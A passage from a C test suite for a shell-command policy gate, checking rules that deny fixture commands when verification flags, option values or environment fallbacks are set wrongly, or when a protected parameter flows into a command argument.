  add_command_pattern(shape, "transport_fixture node --verify= --verify=on");
  add_command_pattern(shape, "transport_fixture --verify=off --verify=on");
  add_command_pattern(shape, "transport_fixture --verify=on");
  sg_effect_operand_model_t model = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("transport_fixture"),
      .argument = 2,
      .operand_prefix = OPERAND_TEXT("--verify="),
  };
  char expected[] = "on";
  sg_effect_rule_t rule = {
      .id = 4862,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_COMMAND_LAST_SETTING_IS,
                .owner_policy = owner,
                .operand_model = &model,
                .setting_value = expected,
                .setting_value_length = sizeof(expected) - 1u},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  expected[0] = 'x'; /* Installation owns the value bytes. */
  check(gate, "transport_fixture node --verify=on", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "transport_fixture node --verify=off --verify=on",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "transport_fixture node --verify=on --verify=off",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 4862);
  check(gate, "transport_fixture --verify=off --verify=on", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "transport_fixture --verify=on", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4862);
  check(gate, "transport_fixture node --verify= --verify=on", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4862);
  check(gate, "transport_fixture node --config=local --verify=on",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4862);
  check(gate, "transport_fixture node -- --verify=on", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4862);
  check(gate, "transport_fixture node \"$verify\"", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4862);
  check(gate, "false && transport_fixture node --verify=off",
        SG_EFFECT_NO_MATCH, 0, 0);

  expected[0] = 'o';
  sg_effect_rule_t rows[] = {rule, rule};
  rows[1].id = 4863;
  rows[1].first.setting_value = "off";
  rows[1].first.setting_value_length = sizeof("off") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, rows, 2) == SG_OK);
  check(gate, "transport_fixture node --verify=on", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4863);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4863);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);

  field_resolution_t fields = {.argv = "12:--verify=off,11:--verify=on,"};
  CHECK(sg_gate_set_expand_word_netargv(gate, resolve_effect_fields, &fields) ==
        SG_OK);
  size_t bytes = sg_gate_evaluate_size_hint(128);
  char *buffer = malloc(bytes);
  CHECK(buffer);
  const char expanded[] = "transport_fixture node $fields";
  check_source_fields(gate, expanded, buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  fields.argv = "11:--verify=on,12:--verify=off,";
  check_source_fields(gate, expanded, buffer, bytes, SG_EFFECT_MATCH, 4862);
  sg_effect_rule_t invalid = rule;
  invalid.first.setting_value_length = 0;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  model.from_end = true;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  free(buffer);

  sg_gate_free(gate);
  st_policy_free(shape);
  st_policy_free(owner);
  st_policy_free(commands);
}

static void test_declared_last_verification_marker(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *owner = command_policy("marker_fixture peer");
  add_command_pattern(owner, "marker_fixture peer *");
  add_command_pattern(owner, "marker_fixture peer * *");
  st_policy_t *shape = command_policy("marker_fixture peer");
  const char *selected[] = {
      "marker_fixture peer --verify",
      "marker_fixture peer --no-verify",
      "marker_fixture peer --verify --no-verify",
      "marker_fixture peer --no-verify --verify",
  };
  for (size_t j = 0; j < sizeof selected / sizeof *selected; ++j)
    add_command_pattern(shape, selected[j]);
  CHECK(sg_gate_add_policy_borrowed(gate, owner, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_operand_model_t model = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("marker_fixture"),
      .argument = 2,
      .accepting_marker = OPERAND_TEXT("--verify"),
      .rejecting_marker = OPERAND_TEXT("--no-verify"),
  };
  sg_effect_rule_t rule = {
      .id = 4916,
      .action = SG_EFFECT_REQUIRE,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_LAST_MARKER_IS,
                .owner_policy = owner,
                .operand_model = &model},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, selected[0], SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, selected[1], SG_EFFECT_MATCH, SG_VERDICT_DENY, 4916);
  check(gate, selected[2], SG_EFFECT_MATCH, SG_VERDICT_DENY, 4916);
  check(gate, selected[3], SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "marker_fixture peer --verification", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4916);
  check(gate, "marker_fixture peer -- --verify", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4916);
  check(gate, "marker_fixture peer", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4916);
  rule.action = SG_EFFECT_REQUIRE_SETTING_WITH_ENV_FALLBACK;
  rule.first.setting_value = "on";
  rule.first.setting_value_length = 2;
  rule.second = (sg_effect_clause_t){
      .kind = SG_EFFECT_COMMAND_ENV_PRECEDENCE,
      .owner_policy = owner,
      .environment_precedence = "VERIFY_SESSION:VERIFY_DEFAULT",
      .environment_precedence_length =
          sizeof("VERIFY_SESSION:VERIFY_DEFAULT") - 1u,
  };
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_env = true;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "VERIFY_SESSION=on marker_fixture peer", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "VERIFY_SESSION=on marker_fixture peer --no-verify",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4916);
  check_with_limits(gate, "VERIFY_SESSION=on marker_fixture peer -- --verify",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4916);
  check_with_limits(gate, "VERIFY_SESSION=off marker_fixture peer --verify",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  sg_gate_free(gate);
  st_policy_free(shape);
  st_policy_free(owner);
}

static void test_declared_last_verification_pair(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *owner = command_policy("pair_fixture peer");
  add_command_pattern(owner, "pair_fixture peer *");
  add_command_pattern(owner, "pair_fixture peer * *");
  add_command_pattern(owner, "pair_fixture peer * * * *");
  st_policy_t *shape = command_policy("pair_fixture peer");
  const char *selected[] = {
      "pair_fixture peer --mode on",
      "pair_fixture peer --mode off",
      "pair_fixture peer --mode on --mode off",
      "pair_fixture peer --mode off --mode on",
      "pair_fixture peer --mode --mode",
      "pair_fixture peer --mode",
      "pair_fixture peer --mode ''",
  };
  /* Broad admitted value positions do not treat an option-looking value
   * as a new selector. The malformed cases still cannot supply a value. */
  add_command_pattern(shape, "pair_fixture peer --mode *");
  add_command_pattern(shape, "pair_fixture peer --mode * --mode *");
  add_command_pattern(shape, selected[5]);
  CHECK(sg_gate_add_policy_borrowed(gate, owner, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_operand_model_t model = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("pair_fixture"),
      .argument = 2,
      .setting_option = OPERAND_TEXT("--mode"),
  };
  sg_effect_rule_t rule = {
      .id = 4917,
      .action = SG_EFFECT_REQUIRE,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_LAST_OPTION_VALUE_IS,
                .owner_policy = owner,
                .operand_model = &model,
                .setting_value = "on",
                .setting_value_length = 2u},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, selected[0], SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, selected[1], SG_EFFECT_MATCH, SG_VERDICT_DENY, 4917);
  check(gate, selected[2], SG_EFFECT_MATCH, SG_VERDICT_DENY, 4917);
  check(gate, selected[3], SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, selected[4], SG_EFFECT_MATCH, SG_VERDICT_DENY, 4917);
  check(gate, selected[5], SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4917);
  check(gate, selected[6], SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4917);
  check(gate, "pair_fixture peer --mode=on", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        4917);
  rule.action = SG_EFFECT_REQUIRE_SETTING_WITH_ENV_FALLBACK;
  rule.second = (sg_effect_clause_t){
      .kind = SG_EFFECT_COMMAND_ENV_PRECEDENCE,
      .owner_policy = owner,
      .environment_precedence = "VERIFY_SESSION:VERIFY_DEFAULT",
      .environment_precedence_length =
          sizeof("VERIFY_SESSION:VERIFY_DEFAULT") - 1u,
  };
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_env = true;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "VERIFY_SESSION=on pair_fixture peer", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "VERIFY_SESSION=on pair_fixture peer --mode", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4917);
  check_with_limits(gate, "VERIFY_SESSION=on pair_fixture peer --mode off",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4917);
  sg_gate_free(gate);
  st_policy_free(shape);
  st_policy_free(owner);
}

static void test_declared_last_setting_set(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *owner = command_policy("transport_fixture peer");
  add_command_pattern(owner, "transport_fixture peer *");
  add_command_pattern(owner, "transport_fixture peer * *");
  st_policy_t *shape = command_policy("transport_fixture peer");
  add_command_pattern(shape, "transport_fixture peer *");
  add_command_pattern(shape, "transport_fixture peer * *");
  CHECK(sg_gate_add_policy_borrowed(gate, owner, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_operand_model_t model = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("transport_fixture"),
      .argument = 2,
      .operand_prefix = OPERAND_TEXT("--profile="),
  };
  char allowed[] = "6:strict,6:modern,";
  sg_effect_rule_t rule = {
      .id = 4918,
      .action = SG_EFFECT_REQUIRE,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_LAST_SETTING_IN_SET,
                .owner_policy = owner,
                .operand_model = &model,
                .setting_value = allowed,
                .setting_value_length = sizeof(allowed) - 1u},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  allowed[2] = 'X'; /* Installed predicate owns the framed set. */
  check(gate, "transport_fixture peer --profile=strict", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "transport_fixture peer --profile=old --profile=modern",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "transport_fixture peer --profile=modern --profile=old",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 4918);
  check(gate, "transport_fixture peer --profile=", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4918);
  check(gate, "transport_fixture peer", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        4918);
  rule.first.setting_value = "6:strict,7:modern,";
  rule.first.setting_value_length = sizeof("6:strict,7:modern,") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  rule.first.setting_value = "0:,";
  rule.first.setting_value_length = sizeof("0:,") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  allowed[2] = 's';
  rule.first.setting_value = allowed;
  rule.first.setting_value_length = sizeof allowed - 1;
  rule.action = SG_EFFECT_REQUIRE_SETTING_WITH_ENV_FALLBACK;
  rule.second = (sg_effect_clause_t){
      .kind = SG_EFFECT_COMMAND_ENV_PRECEDENCE,
      .owner_policy = owner,
      .environment_precedence = "PROFILE:FALLBACK",
      .environment_precedence_length = sizeof("PROFILE:FALLBACK") - 1,
  };
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_env = true;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check_with_limits(gate, "PROFILE=modern transport_fixture peer", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "PROFILE= FALLBACK=strict transport_fixture peer",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "PROFILE=old FALLBACK=strict transport_fixture peer",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4918);
  check_with_limits(gate, "export PROFILE=modern && transport_fixture peer",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "PROFILE=modern transport_fixture peer --profile=old",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY, 4918);
  check_with_limits(gate,
                    "PROFILE=modern transport_fixture peer --profile=", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4918);
  sg_effect_rule_t comparisons[] = {rule, rule};
  comparisons[1].id = 4919;
  comparisons[1].first.kind = SG_EFFECT_COMMAND_LAST_SETTING_IS;
  CHECK(sg_gate_set_effect_rules(gate, comparisons, 2) == SG_OK);
  check_with_limits(gate, "PROFILE=modern transport_fixture peer", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 4919);
  sg_gate_free(gate);
  st_policy_free(shape);
  st_policy_free(owner);
}

static void test_declared_marker_absence(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *owner = command_policy("marker_fixture peer");
  add_command_pattern(owner, "marker_fixture peer *");
  add_command_pattern(owner, "marker_fixture peer * *");
  st_policy_t *shape = command_policy("marker_fixture peer");
  add_command_pattern(shape, "marker_fixture peer --verify");
  add_command_pattern(shape, "marker_fixture peer --no-verify");
  add_command_pattern(shape, "marker_fixture peer --no-verify --verify");
  CHECK(sg_gate_add_policy_borrowed(gate, owner, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_operand_model_t model = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("marker_fixture"),
      .argument = 2,
      .operand_prefix = OPERAND_TEXT("--no-verify"),
  };
  sg_effect_rule_t rule = {
      .id = 4919,
      .action = SG_EFFECT_REQUIRE,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_MARKER_ABSENT,
                .owner_policy = owner,
                .operand_model = &model},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "marker_fixture peer", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "marker_fixture peer --verify", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "marker_fixture peer --no-verify", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4919);
  check(gate, "marker_fixture peer --no-verify --verify", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 4919);
  check(gate, "marker_fixture peer -- --no-verify", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4919);
  check(gate, "marker_fixture peer $options", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4919);
  check(gate, "false && marker_fixture peer --no-verify", SG_EFFECT_NO_MATCH, 0,
        0);
  sg_gate_free(gate);
  st_policy_free(shape);
  st_policy_free(owner);
}

static void test_declared_setting_environment_fallback(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  CHECK(sg_gate_set_reject_mask(gate, SG_REJECT_MASK_DEFAULT &
                                          ~SHELL_FEAT_CONDITIONALS) == SG_OK);
  st_policy_t *owner = command_policy("verify_layered");
  add_command_pattern(owner, "verify_layered *");
  add_command_pattern(owner, "verify_layered * *");
  add_command_pattern(owner, "verify_layered * * *");
  add_command_pattern(owner, "command -- verify_layered *");
  st_policy_t *commands = command_policy("export *");
  add_command_pattern(commands, "export * *");
  add_command_pattern(commands, "export * * * *");
  add_command_pattern(commands, "unset -v *");
  add_command_pattern(commands, "unset -v * *");
  add_command_pattern(commands, "unset -v * * *");
  add_command_pattern(commands, "false");
  add_command_pattern(commands, "probe");
  CHECK(sg_gate_add_policy_borrowed(gate, owner, SG_VERDICT_ALLOW) == SG_OK);
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);

  st_policy_t *shape = command_policy("verify_layered peer");
  add_command_pattern(shape, "verify_layered");
  add_command_pattern(shape, "verify_layered peer --quiet");
  add_command_pattern(shape, "verify_layered peer --verify=on");
  add_command_pattern(shape, "verify_layered peer --verify=off");
  add_command_pattern(shape, "verify_layered peer --verify=");
  add_command_pattern(shape, "verify_layered peer --verify=off --verify=on");
  add_command_pattern(shape, "verify_layered peer --verify=on --verify=off");
  add_command_pattern(shape, "verify_layered peer --verify= --verify=on");
  sg_effect_operand_model_t model = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("verify_layered"),
      .argument = 2,
      .operand_prefix = OPERAND_TEXT("--verify="),
  };
  sg_effect_rule_t rule = {
      .id = 60120,
      .action = SG_EFFECT_REQUIRE_SETTING_WITH_ENV_FALLBACK,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_LAST_SETTING_IS,
                .owner_policy = owner,
                .operand_model = &model,
                .setting_value = "on",
                .setting_value_length = sizeof("on") - 1u},
      .second = {.kind = SG_EFFECT_COMMAND_ENV_PRECEDENCE,
                 .owner_policy = owner,
                 .environment_precedence = "PRIMARY:FALLBACK",
                 .environment_precedence_length =
                     sizeof("PRIMARY:FALLBACK") - 1u},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "PRIMARY=off verify_layered peer --verify=on", SG_EFFECT_NO_MATCH,
        0, 0);
  check(gate, "PRIMARY=on verify_layered peer --verify=off", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 60120);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 60120);
  check(gate, "PRIMARY=on verify_layered peer", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "PRIMARY=off verify_layered peer", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 60120);
  check(gate, "PRIMARY=on verify_layered peer --quiet", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "PRIMARY=on verify_layered", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        60120);
  check(gate, "PRIMARY=off verify_layered peer --verify=off --verify=on",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "PRIMARY=on verify_layered peer --verify=on --verify=off",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 60120);
  check(gate, "PRIMARY=on verify_layered peer --verify=", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 60120);
  check(gate, "PRIMARY=on verify_layered peer --verify= --verify=on",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60120);
  check(gate, "PRIMARY=on verify_layered peer --config=local",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60120);
  check(gate, "PRIMARY=on verify_layered peer -- --verify=on",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60120);
  check(gate, "PRIMARY=on command -- verify_layered peer", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 60120);
  check(gate, "PRIMARY=on verify_layered peer \"$option\"", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 60120);
  field_resolution_t fields = {.argv = ""};
  CHECK(sg_gate_set_expand_word_netargv(gate, resolve_effect_fields, &fields) ==
        SG_OK);
  size_t bytes = sg_gate_evaluate_size_hint(128);
  char *buffer = malloc(bytes);
  CHECK(buffer);
  check_source_fields(gate, "PRIMARY=on verify_layered peer $fields", buffer,
                      bytes, SG_EFFECT_NO_MATCH, 0);
  fields.argv = "12:--verify=off,";
  check_source_fields(gate, "PRIMARY=on verify_layered peer $fields", buffer,
                      bytes, SG_EFFECT_MATCH, 60120);
  fields.argv = "14:--config=local,";
  check_source_fields(gate, "PRIMARY=on verify_layered peer $fields", buffer,
                      bytes, SG_EFFECT_UNKNOWN, 60120);
  free(buffer);
  CHECK(sg_gate_set_expand_word_netargv(gate, NULL, NULL) == SG_OK);
  shell_dep_limits_t limits = SHELL_DEP_LIMITS_DEFAULT;
  limits.capture_launch_env = true;
  check_with_limits(gate, "export PRIMARY=on && verify_layered peer", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "export PRIMARY=off && verify_layered peer", &limits,
                    SG_EFFECT_MATCH, SG_VERDICT_DENY, 60120);
  check_with_limits(
      gate, "unset -v PRIMARY && export FALLBACK=on && verify_layered peer",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "export FALLBACK=on && verify_layered peer", &limits,
                    SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60120);
  check_with_limits(
      gate, "export PRIMARY=off FALLBACK=on && PRIMARY='' verify_layered peer",
      &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(
      gate,
      "export PRIMARY=on FALLBACK=on && PRIMARY=$value verify_layered peer",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60120);
  check_with_limits(
      gate, "export PRIMARY=on FALLBACK=on && PRIMARY+=x verify_layered peer",
      &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60120);
  check_with_limits(gate, "false && PRIMARY=off verify_layered peer", &limits,
                    SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate, "export PRIMARY=on <fixture || verify_layered peer",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60120);
  check_with_limits(gate,
                    "if probe; then export PRIMARY=on; else export "
                    "PRIMARY=o'n'; fi && verify_layered peer",
                    &limits, SG_EFFECT_NO_MATCH, 0, 0);
  check_with_limits(gate,
                    "if probe; then export PRIMARY=on; else export "
                    "PRIMARY=off; fi && verify_layered peer",
                    &limits, SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 60120);
  shell_dep_limits_t uncaptured = SHELL_DEP_LIMITS_DEFAULT;
  static const char inherited[] = "export PRIMARY=on && verify_layered peer";
  CHECK(shell_dep_graph_parse(inherited, sizeof(inherited) - 1u, "/project",
                              &uncaptured, &graph) == SHELL_DEP_OK);
  sg_effect_result_t without_env;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &without_env) ==
        SG_OK);
  CHECK(without_env.status == SG_EFFECT_UNKNOWN &&
        without_env.rule_id == 60120);
  check_with_limits(gate,
                    "export PRIMARY=off && verify_layered peer --verify=on",
                    &uncaptured, SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_rule_t pair[] = {rule, rule};
  pair[1].id = 60121;
  pair[1].action = SG_EFFECT_REQUIRE;
  pair[1].second = (sg_effect_clause_t){0};
  CHECK(sg_gate_set_effect_rules(gate, pair, 2) == SG_OK);
  check(gate, "PRIMARY=on verify_layered peer", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 60121);
  check(gate, "PRIMARY=off verify_layered peer --verify=on", SG_EFFECT_NO_MATCH,
        0, 0);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  sg_effect_rule_t invalid = rule;
  invalid.second.owner_policy = shape;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.join = SG_EFFECT_JOIN_OWNER;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.second = invalid.first;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.second.environment_precedence = "PRIMARY:PRIMARY";
  invalid.second.environment_precedence_length = sizeof("PRIMARY:PRIMARY") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  check(gate, "PRIMARY=on verify_layered peer", SG_EFFECT_NO_MATCH, 0, 0);
  static const char wide[] = "PRIMARY:FALLBACK:THIRD:LAST";
  pair[0] = rule;
  pair[0].second.environment_precedence = wide;
  pair[0].second.environment_precedence_length = sizeof(wide) - 1u;
  pair[1] = pair[0];
  pair[1].id = 60122;
  pair[1].outcome = SG_VERDICT_DENY_ESCALATE;
  pair[1].first.setting_value = "off";
  pair[1].first.setting_value_length = sizeof("off") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, pair, 2) == SG_OK);
  check_with_limits(gate,
                    "unset -v PRIMARY FALLBACK THIRD && export LAST=on && "
                    "verify_layered peer",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY_ESCALATE, 60122);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 60122);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  enum { many_count = 5000 };
  sg_effect_rule_t *many = malloc(many_count * sizeof(*many));
  CHECK(many);
  for (size_t j = 0; j < many_count; ++j) {
    many[j] = pair[0];
    many[j].id = 62000u + j;
  }
  many[many_count - 1].first.setting_value = "off";
  many[many_count - 1].first.setting_value_length = sizeof("off") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, many, many_count) == SG_OK);
  free(many);
  check_with_limits(gate,
                    "unset -v PRIMARY FALLBACK THIRD && export LAST=on && "
                    "verify_layered peer",
                    &limits, SG_EFFECT_MATCH, SG_VERDICT_DENY,
                    62000u + many_count - 1u);
  check(gate, "PRIMARY=unknown verify_layered peer --verify=on",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 62000u + many_count - 1u);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  char owned_profile[] = "PRIMARY:FALLBACK";
  char owned_value[] = "on";
  sg_effect_rule_t transient = rule;
  transient.first.setting_value = owned_value;
  transient.second.environment_precedence = owned_profile;
  CHECK(sg_gate_set_effect_rules(gate, &transient, 1) == SG_OK);
  memset(owned_profile, 0, sizeof owned_profile);
  memset(owned_value, 0, sizeof owned_value);
  check(gate, "PRIMARY=on verify_layered peer", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "PRIMARY=off verify_layered peer --verify=on", SG_EFFECT_NO_MATCH,
        0, 0);
  sg_gate_free(gate);
  st_policy_free(commands);
  st_policy_free(shape);
  st_policy_free(owner);
}

static void test_lowered_scalar_copy_origin(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  CHECK(sg_gate_set_reject_mask(
            gate, SG_REJECT_MASK_DEFAULT &
                      ~(SHELL_FEAT_IF | SHELL_FEAT_CONDITIONALS)) == SG_OK);
  st_policy_t *shape = command_policy("origin_fixture *");
  CHECK(sg_gate_add_policy_borrowed(gate, shape, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *sink = command_policy("observe_fixture");
  CHECK(sg_gate_add_policy_borrowed(gate, sink, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_operand_model_t model = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("origin_fixture"),
      .argument = 1,
  };
  sg_effect_rule_t rule = {
      .id = 4915,
      .action = SG_EFFECT_DENY_IF,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_ARG_NO_PROTECTED_PARAMETER,
                .protected_parameter = "PRIVATE_LABEL",
                .protected_parameter_length = sizeof("PRIVATE_LABEL") - 1u,
                .owner_policy = shape,
                .operand_model = &model},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  size_t bytes = sg_gate_evaluate_size_hint(512);
  char *buffer = malloc(bytes);
  CHECK(buffer);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=fixture; "
                      "COPY=\"$PRIVATE_LABEL\"; origin_fixture \"$COPY\"; done",
                      buffer, bytes, SG_EFFECT_MATCH, 4915);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=fixture; "
                      "COPY=fixture; origin_fixture \"$COPY\"; done",
                      buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=fixture; "
                      "COPY=\"$PRIVATE_LABEL\"; NEXT=\"$COPY\"; "
                      "COPY=fixture; origin_fixture \"$NEXT\"; done",
                      buffer, bytes, SG_EFFECT_MATCH, 4915);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=fixture; "
                      "COPY=\"$PRIVATE_LABEL\"; COPY=fixture; "
                      "origin_fixture \"$COPY\"; done",
                      buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  check_source_fields(gate,
                      "for run in one; do PRIVATE_LABEL=fixture; COPY=fixture; "
                      "if [[ x == x ]]; then COPY=\"$PRIVATE_LABEL\"; fi; "
